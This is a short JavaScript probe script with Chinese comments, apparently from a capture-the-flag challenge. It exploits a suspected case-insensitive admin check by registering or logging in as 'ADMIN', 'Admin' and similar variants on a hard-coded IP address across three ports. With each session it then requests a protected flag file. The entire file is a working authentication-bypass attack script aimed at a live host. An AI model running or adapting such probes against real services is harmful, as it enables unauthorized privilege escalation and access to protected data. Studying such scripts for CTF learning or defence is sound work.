// probe63: 大小写折叠假设
// 注册唯一性检查是大小写敏感的（admin 已存在 -> 409，但 ADMIN 可注册）
// 若 /cos 的 admin 判定用 strings.EqualFold / ToLower(username)=="admin"，
// 则 ADMIN / Admin / aDmin 的会话就能过闸 → 拿 flag-part2。
const HOST = '110.42.47.164';

const call = async (port, path, opt = {}, sid) => {
  const h = { ...(opt.headers || {}) };
  if (sid) h.cookie = `sid=${sid}`;
  const r = await fetch(`http://${HOST}:${port}${path}`, { ...opt, headers: h });
  const t = await r.text();
  const sc = r.headers.getSetCookie ? r.headers.getSetCookie() : [];
  const m = sc.join(';').match(/sid=([0-9a-fA-F]+)/);
  return { status: r.status, text: t, sid: m ? m[1] : null };
};

const CASES = ['ADMIN', 'Admin', 'aDmin', 'admIn', 'ADmiN', 'Admin_', 'ADMIN_', 'admiN', 'ADMIN1', 'Admin1'];

const run = async (port) => {
  console.log(`\n########## ${HOST}:${port}`);
  for (const u of CASES) {
    const pw = 'CaseCheck!' + Date.now().toString(36);
    // 注册（可能 409 若已被污染）
    const rg = await call(port, '/api/register', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ username: u, password: pw }) });
    let sid = rg.sid;
    let how = 'register';
    if (rg.status === 409) {
      // 已存在 -> 尝试登录（密码可能是我之前设的或未知）
      const lg = await call(port, '/api/login', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ username: u, password: pw }) });
      sid = lg.sid; how = `login(${lg.status})`;
    }
    if (!sid) {
      console.log(`  ${u.padEnd(8)} REG=${rg.status} ${how} -> 无 sid`);
      continue;
    }
    const me = await call(port, '/api/me', {}, sid);
    const cos = await call(port, '/cos/blog-assets-1250000000/flag-part2.txt', {}, sid);
    const flagHit = cos.status === 200;
    console.log(`  ${u.padEnd(8)} REG=${String(rg.status).padEnd(3)} sid=${sid.slice(0, 8)}… me=${me.status}${me.text.trim()} cos=${cos.status} len=${cos.text.length}${flagHit ? '  <<<<<< 200 FLAG!!!' : ''}`);
    if (flagHit) console.log(`\n>>> FLAG PART2 BODY:\n${cos.text}\n`);
  }
};

(async () => {
  for (const p of [32042, 32044, 32046]) {
    try { await run(p); } catch (e) { console.log(`  ${p} err ${e.message}`); }
  }
})();
